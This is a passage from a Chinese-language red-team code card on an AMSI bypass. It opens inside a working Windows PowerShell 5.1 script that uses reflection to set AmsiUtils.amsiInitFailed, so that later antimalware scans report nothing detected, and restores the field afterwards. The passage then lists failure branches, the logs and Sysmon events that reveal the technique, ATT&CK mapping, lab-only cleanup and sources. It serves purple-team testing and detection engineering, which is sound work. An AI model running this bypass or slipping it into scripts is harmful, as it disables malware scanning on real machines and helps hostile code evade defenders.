    if (-not $KnownFields.ContainsKey($FieldName)) {
        Stop-Cskf 1 'E_ARG' 'patch_field is not in the known field list'
    }
    if ($LogLevel -notin $AllowedLogLevels) {
        Stop-Cskf 1 'E_ARG' 'log_level must be DEBUG, INFO, WARN or ERROR'
    }
    $CurrentLevelNumber = Get-LevelNumber $LogLevel
    $FieldVersion = $KnownFields[$FieldName]

    Write-CskfLog 'INFO' 'config.loaded' 0 ('config loaded: patch_field=' + $FieldName +
        '(' + $PatchRes.Source + ') log_level=' + $LogLevel + '(' + $LevelRes.Source + ')' +
        ' config=' + $ConfigRes.Source + ' selftest=' + $Cli.Selftest)

    # 版本预检：5.1 专有字段名/行为；PSEdition Core 与 7.x 名称一律拒绝。
    $Edition = if ($PSVersionTable.ContainsKey('PSEdition')) { [string]$PSVersionTable.PSEdition } else { 'Desktop' }
    $Ver = [version]$PSVersionTable.PSVersion
    if ($Edition -ne 'Desktop' -or $Ver.Major -ne 5 -or $Ver.Minor -ne 1) {
        Stop-Cskf 3 'E_VERSION' ('requires Windows PowerShell 5.1, got ' + $Edition + ' ' + $Ver.ToString())
    }
    if ($FieldVersion -ne '5.1') {
        Stop-Cskf 3 'E_VERSION' ('patch_field ' + $FieldName + ' belongs to PowerShell 7.x, not 5.1')
    }

    # 语言模式预检：CLM 下任意反射成员访问受策略限制，不尝试绕过。
    $LanguageMode = [string]$ExecutionContext.SessionState.LanguageMode
    if ($LanguageMode -ne 'FullLanguage') {
        Stop-Cskf 4 'E_PERM' ('reflection requires FullLanguage, got ' + $LanguageMode)
    }

    # 取类型与字段：GetType/GetField 找不到时返回 $null 而不抛异常，必须显式判空。
    $AmsiUtilsType = [Ref].Assembly.GetType($TypeFullName)
    if ($null -eq $AmsiUtilsType) {
        Stop-Cskf 1 'E_NOT_FOUND' ('type not found: ' + $TypeFullName)
    }
    $FieldInfo = $AmsiUtilsType.GetField($FieldName, $BindFlags)
    if ($null -eq $FieldInfo) {
        Stop-Cskf 1 'E_NOT_FOUND' ('field not found with NonPublic|Static (0x28): ' + $FieldName)
    }
    if ($FieldInfo.FieldType -ne $ExpectedFieldTypes[$FieldName]) {
        Stop-Cskf 3 'E_VERIFY' ('field type mismatch: ' + $FieldName + ' is ' + $FieldInfo.FieldType.FullName)
    }
    Write-CskfLog 'DEBUG' 'field.found' 0 ('field resolved: ' + $TypeFullName + '.' + $FieldName +
        ' type=' + $FieldInfo.FieldType.Name + ' flags=0x28 mode=' + $LanguageMode)

    # -Selftest 只读模式：只检查类型与字段是否存在、类型是否匹配，绝不调用 GetValue/SetValue。
    if ($Cli.Selftest) {
        Write-CskfLog 'INFO' 'selftest.ok' 0 ('selftest ok: ' + $TypeFullName + '.' + $FieldName +
            ' exists, type=' + $FieldInfo.FieldType.Name + ' flags=0x28 mode=' + $LanguageMode),
            '', [int]$Sw.ElapsedMilliseconds
        exit 0
    }

    # 置位前检查：先保存原值，再判断是否需要写入；读值会触发 AmsiUtils 静态构造。
    try {
        $OriginalValue = $FieldInfo.GetValue($null)
        $HasOriginal = $true
    } catch {
        Stop-Cskf 4 'E_PERM' ('reading field failed: ' + $_.Exception.GetType().Name)
    }
    $Before = Format-FieldValue $OriginalValue $FieldInfo.FieldType

    if ($FieldName -like '*InitFailed') {
        # bool 标志置 true：使 ScanContent 走 InitFail 短路，返回 AMSI_RESULT_NOT_DETECTED。
        $TargetValue = $true
    } else {
        # IntPtr 上下文/会话只清空为零，触发下次检查重新初始化；不伪造非零指针。
        $TargetValue = [IntPtr]::Zero
    }
    $Target = Format-FieldValue $TargetValue $FieldInfo.FieldType

    if ($OriginalValue -eq $TargetValue) {
        Write-CskfLog 'INFO' 'state.already' 0 ('field already in target state: ' + $FieldName +
            '=' + $Before + '; no write performed'), '', [int]$Sw.ElapsedMilliseconds
        exit 0
    }

    # 执行置位并读回核对；$Modified 置位后 finally 一定尝试恢复原值。
    try {
        $FieldInfo.SetValue($null, $TargetValue)
        $Modified = $true
    } catch [System.UnauthorizedAccessException] {
        Stop-Cskf 4 'E_PERM' ('SetValue denied by access check: ' + $_.Exception.GetType().Name)
    } catch [System.FieldAccessException] {
        Stop-Cskf 4 'E_PERM' ('SetValue blocked on field access (readonly or CLM): ' + $_.Exception.GetType().Name)
    } catch [System.Management.Automation.MethodInvocationException] {
        Stop-Cskf 4 'E_PERM' ('SetValue blocked by runtime policy: ' + $_.Exception.GetType().Name)
    } catch [System.VerificationException] {
        Stop-Cskf 4 'E_PERM' ('SetValue blocked by verification policy: ' + $_.Exception.GetType().Name)
    } catch {
        Stop-Cskf 2 'E_INTERNAL' ('SetValue failed: ' + $_.Exception.GetType().Name)
    }

    $AfterValue = $FieldInfo.GetValue($null)
    $After = Format-FieldValue $AfterValue $FieldInfo.FieldType
    if ($AfterValue -ne $TargetValue) {
        Stop-Cskf 3 'E_VERIFY' ('readback mismatch after SetValue: expected ' + $Target + ', got ' + $After)
    }

    # 只读采集伴随字段的摘要状态，帮助判读初始化依赖；字段缺失时跳过，不影响主结果。
    $Companion = @()
    foreach ($Name in @('amsiInitFailed', 'amsiContext', 'amsiSession')) {
        try {
            $F = $AmsiUtilsType.GetField($Name, $BindFlags)
            if ($null -ne $F) {
                $Companion += ($Name + '=' + (Format-FieldValue ($F.GetValue($null)) $F.FieldType))
            }
        } catch {
            $Companion += ($Name + '=unreadable')
        }
    }
    Write-CskfLog 'INFO' 'state.set' 0 ('field set: ' + $FieldName + ' ' + $Before + '->' + $After +
        ' flags=0x28 mode=' + $LanguageMode + ' ' + ($Companion -join ' ')),
        '', [int]$Sw.ElapsedMilliseconds

    exit 0
} catch {
    # 解包 PowerShell 调用 .NET 方法时可能产生的包装异常，再按 CskfFailure 分类。
    $Ex = $_.Exception
    while ($Ex -is [System.Management.Automation.MethodInvocationException] -and $null -ne $Ex.InnerException) {
        $Ex = $Ex.InnerException
    }
    if ($Ex -is [CskfFailure]) {
        $FinalCode = $Ex.Code
        $FinalShort = $Ex.Short
    } else {
        $FinalCode = 2
        $FinalShort = 'E_INTERNAL'
    }
    Write-CskfLog 'ERROR' 'run.fail' $FinalCode ('failure: ' + $Ex.Message) ($FinalShort + ': ' + $Ex.GetType().Name)
} finally {
    # 恢复分支：只要 SetValue 成功过，就在脚本退出前把字段还原为原值并读回核对。
    if ($Modified -and $HasOriginal -and $null -ne $FieldInfo) {
        try {
            $FieldInfo.SetValue($null, $OriginalValue)
            $Restored = $FieldInfo.GetValue($null)
            if ($Restored -ne $OriginalValue) {
                Write-CskfLog 'ERROR' 'state.restore_fail' 2 ('restore readback mismatch: ' + $FieldName)
                if ($FinalCode -eq 0) { $FinalCode = 2; $FinalShort = 'E_INTERNAL' }
            } else {
                Write-CskfLog 'INFO' 'state.restored' 0 ('field restored: ' + $FieldName + '=' +
                    (Format-FieldValue $Restored $FieldInfo.FieldType))
            }
        } catch {
            Write-CskfLog 'ERROR' 'state.restore_fail' 2 ('restore failed: ' + $_.Exception.GetType().Name)
            if ($FinalCode -eq 0) { $FinalCode = 2; $FinalShort = 'E_INTERNAL' }
        }
        $Modified = $false
    }
    Write-CskfLog 'DEBUG' 'run.end' $FinalCode ('run end: rc=' + $FinalCode + ' ' + $FinalShort +
        ' field=' + $FieldName), '', [int]$Sw.ElapsedMilliseconds
}

exit $FinalCode
```
条件：仅在自有隔离靶场的 Windows PowerShell 5.1 当前会话运行，且语言模式为 `FullLanguage`；先用 `-Selftest` 只读确认 `<PATCH_FIELD>` 字段存在，再用 `-PatchField amsiInitFailed`（或 `CSKF_PATCH_FIELD`、`patch_field`）执行一次置位与恢复；不得在 ConstrainedLanguage、PowerShell 7+、他人主机或生产环境运行，也不得用它替代脚本块日志覆盖验证。
检测/噪声：脚本自身会产生 400/4104 等 PowerShell 会话与脚本块日志（4104 `ScriptBlockText` 含 `AmsiUtils`、`NonPublic`、`Static`、`SetValue` 等文本），置位期间后续脚本块预期留下 AMSI 状态事件 `ScanContent-InitFail`（Analytic 通道需显式开启），进程启动可见 Security 4688/Sysmon 1 命令行；具体事件与字段见「对应检测观测」。
校验：`powershell.exe -NoProfile -Command '$t=$null;$e=$null;[void][System.Management.Automation.Language.Parser]::ParseFile(".\AMSI反射降级.ps1",[ref]$t,[ref]$e); if($e.Count){$e|Format-Table -AutoSize;exit 3}; exit 0'`（在隔离靶场用 Windows PowerShell 5.1 做纯语法解析，不执行脚本逻辑；本卡撰写阶段仅静态核对，未运行该命令与脚本）。

## 预期行为与失败分支

正常链路：解析命令行、`CSKF_*` 环境变量与可选 JSON（按 D02 四层优先级）→ 校验 `<PATCH_FIELD>` 与 `<LOG_LEVEL>` → 版本预检（PSEdition `Desktop`、5.1）→ 语言模式预检（`FullLanguage`）→ `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')` → `GetField($FieldName, NonPublic|Static)` 与 `FieldType` 校验 → 保存原值 → `SetValue` 置位 → `GetValue` 读回核对 → 只读采集伴随字段摘要并输出 `state.set` → `finally` 恢复原值、读回核对并输出 `state.restored` → 退出 0。字段已处于目标状态时输出 `state.already`、不写入、退出 0。`-Selftest` 在 `field.found` 之后输出 `selftest.ok`、不调用 `GetValue`/`SetValue`、退出 0。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 运行于 PowerShell 7+ 或非 5.1 版本 | 版本预检拒绝，不调用反射查找 | 3 | `E_VERSION`（`run.fail`） |
| `<PATCH_FIELD>` 为 7.x 的 `s_` 前缀字段名 | 白名单识别为 7.x，版本预检拒绝，不调用 `GetValue`/`SetValue` | 3 | `E_VERSION`（`run.fail`） |
| `LanguageMode` 为 `ConstrainedLanguage` / `RestrictedLanguage` / `NoLanguage` | 语言模式预检拒绝，不尝试反射，不绕过 CLM | 4 | `E_PERM`（`run.fail`） |
| `AmsiUtils` 类型不存在 | `GetType` 返回 `$null`，未写任何值 | 1 | `E_NOT_FOUND`（`run.fail`） |
| 字段缺失或 `BindingFlags` 不匹配 | `GetField(..., NonPublic\|Static)` 返回 `$null`；日志给出类型名、字段名与 `flags=0x28`；`-Selftest` 可只读复核 | 1 | `E_NOT_FOUND`（`run.fail`） |
| 字段存在但 `FieldType` 与预期 `[bool]`/`[IntPtr]` 不符 | 类型校验拒绝，不写值 | 3 | `E_VERIFY`（`run.fail`） |
| `SetValue` 被 CLM 策略、只读字段或访问检查拦截 | 捕获 `FieldAccessException`/`MethodInvocationException`/`VerificationException`/`UnauthorizedAccessException`；未进入恢复分支（`$Modified` 仍为 `$false`） | 4 | `E_PERM`（`run.fail`） |
| `SetValue` 成功但读回值与目标值不一致 | 触发 `E_VERIFY`，`finally` 尝试恢复原值 | 3 | `E_VERIFY`（`state.set` 未发出，`state.restored` 或 `state.restore_fail`） |
| `finally` 恢复时 `SetValue` 抛异常或读回不一致 | 输出 `state.restore_fail`；若此前无其他错误码则改为 2；当前进程字段可能仍为置位态，需结束该靶场进程 | 2 | `E_INTERNAL`（`state.restore_fail`） |
| 显式 `<CONFIG_FILE>` 不存在或为空路径 | 配置读取前拒绝，不接触 `AmsiUtils` | 1 | `E_ARG`（`run.fail`） |
| JSON 为空、超 1 MiB、带 BOM、非 UTF-8、语法错误或顶层非对象 | 配置解析阶段拒绝 | 3 | `E_JSON`（`run.fail`） |
| JSON 中 `log_level`/`patch_field` 非字符串 | 字段类型校验拒绝 | 3 | `E_VERIFY`（`run.fail`） |
| `Load-JsonConfig` 遇 `UnauthorizedAccessException` | 配置文件读取被拒 | 4 | `E_PERM`（`run.fail`） |
| 未知参数、位置参数、缺值、非法 `<PATCH_FIELD>` 标识符或 `<LOG_LEVEL>` 非枚举 | 命令行/合并校验阶段拒绝 | 1 | `E_ARG`（`run.fail`） |
| `-Help` | 打印用法并退出，不接触 `AmsiUtils` | 0 | `E_OK`（`help`） |
| `-Selftest` | 只检查字段存在与类型匹配，不修改任何值 | 0 | `E_OK`（`selftest.ok`） |

注：字段 `amsiInitFailed` 在 5.1 各构建上是否为 `readonly`、能否经 `FieldInfo.SetValue` 写入，本卡未实测；若某 5.1 构建拒绝写入，脚本归入上表「`SetValue` 被拦截」分支并退出 4，不视为脚本逻辑错误。

## 对应检测观测

以下观测点是库内 [AMSI 相关行为的检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md) 与 [evtx-4104-script-block-logging](../../../../../数字取证/Windows痕迹/Windows取证痕迹手册-Psmths/原文/execution/evtx-4104-script-block-logging.md) 的静态整理；本卡只完成静态核对，未在靶场采集事件。除已在库内源码/文档核验的字段外，事件号与字段取值以目标 Windows/PowerShell 版本 manifest 为准，标注「写卡时回填」的项不编造。

- **PowerShell Operational 事件 400（引擎状态变化 / 会话可用）**：日志 `Microsoft-Windows-PowerShell/Operational`，常见字段 `EngineVersion`、`HostApplication`、`HostVersion`、`NewEngineState`、`PreviousEngineState`、`SequenceNumber`、`RunspaceId`（以 manifest 为准，写卡时回填）。用于确认会话所属引擎版本与宿主启动；`-Version 2` 对照场景下可核对 `EngineVersion` 线索，但 2.0 引擎是否写入该通道需按目标系统核实（写卡时回填）。
- **事件 4104（Script Block Logging）**：`Microsoft-Windows-PowerShell/Operational`，字段 `ScriptBlockText`、`ScriptBlockId`、`Path`、`MessageNumber`、`MessageTotal`，系统段 `System/Execution/ProcessID`、`System/Security/UserID`（见库内 [evtx-4104 注释](../../../../../数字取证/Windows痕迹/Windows取证痕迹手册-Psmths/原文/execution/evtx-4104-script-block-logging.md)）。本卡脚本文本含 `AmsiUtils`、`GetField`、`NonPublic`、`Static`、`SetValue`、`amsiInitFailed` 组合，是内容层线索；`ScriptBlockId` 与 `MessageNumber`/`MessageTotal` 用于重组被拆分的脚本块。4104 取决于脚本块日志策略是否开启，缺失不等于未执行。
- **事件 4103（Module Logging）与事件 800（控制台/宿主启动类事件）**：均在 `Microsoft-Windows-PowerShell/Operational`。4103 记录管道与命令执行细节（库内 [DeepBlueCLI README](../../../../Windows日志分析/Windows日志分析源码-sans-blue-team/原文/README.md) 使用 4103 与 4104 检测可疑 PowerShell）；800 为宿主/控制台启动相关事件，具体字段名与取值以目标版本 manifest 为准（写卡时回填）。两者用于把 4104 的脚本文本与具体管道、会话启动关联，不作为单独判定依据。
- **AMSI 初始化失败与扫描状态事件**：PowerShell 的 AMSI 状态 ETW 在 `Microsoft-Windows-PowerShell` 的 **Analytic** 通道，Task `PSTask.Amsi`，事件 `PSEventId.Amsi_Init`，字段 `state`、`context`（见 [AMSI 检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md) 2.1 节；库内归档的是 7.x 源码，5.1 事件号与 `state` 字符串取值写卡时回填）。`state` 已核验的 7.x 取值包括 `init-False`（初始化成功）、`init-True`（静态构造置失败）、`ScanContent-InitFail`（初始化已失败的后续扫描短路）、`DllNotFoundException`、`AmsiScanBuffer-<hr>`。反射置位发生在初始化之后，预期表现为后续扫描的 `ScanContent-InitFail` 而非新增 `init-True`；Analytic 通道默认不落盘，必须显式开启采集，未看到事件不能推断扫描正常。
- **进程命令行 `-Version 2`**：Security 4688（开启命令行审核）的 `CommandLine`/`ParentProcessName`、Sysmon 1（ProcessCreate）的 `CommandLine`/`Image`/`ParentCommandLine`/`User`。检测假设为 PowerShell 进程命令行含 `-Version 2` 或 `-v 2` 且与 4104/4103 缺失形成时间关联；合法旧脚本兼容也会触发，需结合父进程与后续行为排除。
- **Sysmon 7（ImageLoad）与 12/13/14（注册表）**：Sysmon 7 的 `ImageLoaded` 用于确认 `amsi.dll` 与提供程序 DLL（如 `MpOav.dll`）是否按预期从 `System32` 加载，字段 `Signed`、`SignatureStatus`；库内规则参考 [include_mshta_amsi_bypass.xml](../../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/7_image_load/include_mshta_amsi_bypass.xml)。Sysmon 12/13/14 监控 `HKLM\Software\Microsoft\AMSI\Providers` 与 `HKLM\Software\Microsoft\AMSI\FeatureBits`，参考 [include_amsi_provider_changes.xml](../../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_amsi_provider_changes.xml)；本卡不改动这些键，规则只用于排除同期其他 AMSI 篡改行为。
- **脚本日志篡改的排除项**：Sysmon 12/13/14 对 `HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging` 的监控可参考 [include_windows_powershell_logging_tampering.xml](../../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_windows_powershell_logging_tampering.xml)；CodeIntegrity 3040/3041、Defender 1116/1117 与 `Microsoft-Windows-DotNETRuntime` 反射相关事件作为补充观测，字段取值写卡时回填。
- **ATT&CK 回填**：主技术 `T1562.001`（Impair Defenses: Disable or Modify Tools）——本卡验证的是 AMSI 初始化依赖与状态降级，属于削弱/规避安全工具的范畴；相关执行上下文技术 `T1059.001`（Command and Scripting Interpreter: PowerShell）。库内尚未建立本卡对应的检测映射表，映射文档链接写卡时回填；已有机制映射见 [AMSI 检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md) 与 [无文件执行与脚本引擎：检测映射](../../../../内存与执行环境/无文件执行与脚本引擎/检测映射.md)。

## 清理与回滚

- 脚本级自动回滚：正常路径与可恢复异常路径均在 `finally` 中把 `<PATCH_FIELD>` 恢复为置位前保存的原值并读回核对，输出 `state.restored`；`state.already` 与 `-Selftest` 路径未写入任何值，无需回滚。恢复失败时输出 `state.restore_fail` 并返回 2，此时当前进程的字段可能仍为置位态，应结束该靶场 PowerShell 进程（仅结束已确认的自建靶场会话），不要继续在该进程执行其他验证。
- 进程级清理：AMSI 上下文与会话是进程内状态，进程退出后由系统回收，无跨进程或注册表残留。若需彻底复位，关闭隔离靶场会话或虚拟机并恢复测试前快照；核对新开会话中 `$PSVersionTable.PSVersion`、`$ExecutionContext.SessionState.LanguageMode` 与 `Get-Process` 列表均符合测试前基线。
- 临时配置与环境变量：测试用 `cskf.json` 只放在隔离靶场临时目录，结束后删除，不提交入库；只在当前 shell 临时设置的环境变量用 `Remove-Item Env:CSKF_PATCH_FIELD, Env:CSKF_CONFIG, Env:CSKF_LOG_LEVEL`（PowerShell）或 `unset CSKF_PATCH_FIELD CSKF_CONFIG CSKF_LOG_LEVEL`（Bash）清除，并在新开 shell 中确认不存在。
- 观测配置恢复：若为采集 Analytic 通道或 Sysmon 事件临时调整过日志配置，按事先备份的配置恢复（如 `wevtutil sl` / `sysmon -c <备份配置>` 或恢复快照），删除导出的 evtx 副本与 `stderr` 日志重定向文件；核对配置与测试前一致。
- 不写入仓库的产物：本卡只保留 Markdown 文件，不提交 `.ps1` 运行副本、日志、JSON 配置文件、转储或二进制；脚本内容以代码单元为准按需复制到靶场临时目录。

## 来源与许可

### 库内文件

- [数据契约](../../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符与四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../../RED-C2X-HANDOFF.md)：R-C2X-30 需求行、认领状态与完成标准。
- [免杀与终端规避代码卡 README](../../../../README.md)：`规避/AMSI/` 用途与 R-C2X-30 行（本次按限制只写卡文件，未改 README 与交接表）。
- [AMSI 架构与绕过 README](../../../../终端检测机制深挖/AMSI架构与绕过/README.md)、[机制与源码拆解](../../../../终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md)、[检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md)、[拆解注释：PowerShell `AmsiUtils` 初始化与扫描路径](../../../../终端检测机制深挖/AMSI架构与绕过/拆解注释/PowerShell-AmsiUtils初始化与扫描路径注释.md)：初始化状态机、`AMSI_RESULT` 语义、失败即放行、ETW 状态事件与 5.1/7.x 差异说明。
- [终端检测机制官方文档：AMSI 门户](../../../../终端检测机制官方文档/MicrosoftDocs-win32/desktop-src/AMSI/antimalware-scan-interface-portal.md)、[关于 Windows PowerShell 5.1](../../../../内存与执行环境/无文件执行与脚本引擎/上游原文/MicrosoftDocs-PowerShell-Docs/reference/5.1/Microsoft.PowerShell.Core/About/about_Windows_PowerShell_5.1.md)、[无文件执行与脚本引擎：检测映射](../../../../内存与执行环境/无文件执行与脚本引擎/检测映射.md)、[4104 脚本块日志](../../../../../数字取证/Windows痕迹/Windows取证痕迹手册-Psmths/原文/execution/evtx-4104-script-block-logging.md)、[DeepBlueCLI README](../../../../Windows日志分析/Windows日志分析源码-sans-blue-team/原文/README.md)：事件与版本背景。
- [Windows - AMSI Bypass（PayloadsAllTheThings）](<../../../../../参考资料/引用原文/公开文章与工具选编/PayloadsAllTheThings/Windows - AMSI Bypass.md>) 与 [来源说明：公开文章与工具选编](../../../../../参考资料/来源说明/红队与对抗/公开文章与工具选编.md)：5.1 反射字段名与 `-Version 2` 前提的公开记录；仅引用字段名与版本条件，不复制其中关闭日志或字节补丁实现。
- [来源说明：AMSI 架构与绕过](../../../../../参考资料/来源说明/红队与对抗/AMSI架构与绕过.md)：上游版本、许可与「5.1 与 7.x 差异未逐行比对」的已知缺口。

### 出处明细

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可 |
| --- | --- | --- | --- | --- | --- |
| Windows - AMSI Bypass（库内 [原文](<../../../../../参考资料/引用原文/公开文章与工具选编/PayloadsAllTheThings/Windows - AMSI Bypass.md>)） | swisskyrepo（Swissky） | <https://github.com/swisskyrepo/PayloadsAllTheThings/blob/46208ca898be29436203350e05865826e2b71fcd/Methodology%20and%20Resources/Windows%20-%20AMSI%20Bypass.md> | 提交 `46208ca898be29436203350e05865826e2b71fcd`（2023-11-01） | 2026-12-22 | MIT（Copyright 2019 Swissky，见 [来源说明](../../../../../参考资料/来源说明/红队与对抗/公开文章与工具选编.md)） |
| 机制与源码拆解、AmsiUtils 初始化与扫描路径注释、检测映射（库内 [AMSI 架构与绕过](../../../../终端检测机制深挖/AMSI架构与绕过/README.md)） | PowerShell 团队 / MicrosoftDocs / 本库整理 | <https://github.com/PowerShell/PowerShell>、<https://github.com/MicrosoftDocs/sdk-api>、<https://learn.microsoft.com/en-us/windows/win32/secbp/antimalware-scan-interface-portal> | PowerShell 源码提交 `6460b241f9291c850a0df92000b3544191739748`（7.x）；sdk-api `656e9656bfaef34dd29cd7ee9e1146aec17e924c`；win32 `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583` | 2026-12-22 | PowerShell/MIT；sdk-api 文档 CC BY 4.0、代码 MIT；win32 文档 CC BY 4.0 |
| about_Windows_PowerShell_5.1（库内 [原文](../../../../内存与执行环境/无文件执行与脚本引擎/上游原文/MicrosoftDocs-PowerShell-Docs/reference/5.1/Microsoft.PowerShell.Core/About/about_Windows_PowerShell_5.1.md)） | Microsoft | <https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_windows_powershell_5.1?view=powershell-5.1> | PowerShell 5.1 文档 | 2026-12-22 | Microsoft 文档 CC BY 4.0（以原站声明为准） |
| AMSI反射降级（本卡） | 本项目（WorkBuddy 补写） | 库内 `知识库/检测响应/免杀与终端规避/代码卡/规避/AMSI/AMSI反射降级.md` | R-C2X-D02 口径，卡内脚本为原创 | 2026-12-22 | 项目补写，MIT |

未核实项：Windows PowerShell 5.1 各构建的 `AmsiUtils` 私有字段名与 `readonly` 属性、`amsiInitFailed` 反射 `SetValue` 的实际可行性与异常类型、5.1 的 AMSI 状态 ETW 事件号与 `state` 字符串、4103/800/400 在 2.0 与 5.1 引擎下的具体字段取值，以及 `-Version 2` 在启用脚本块日志策略时的实际日志覆盖。本卡证据状态为「文档核对」，上述项留待隔离靶场核验后回填。
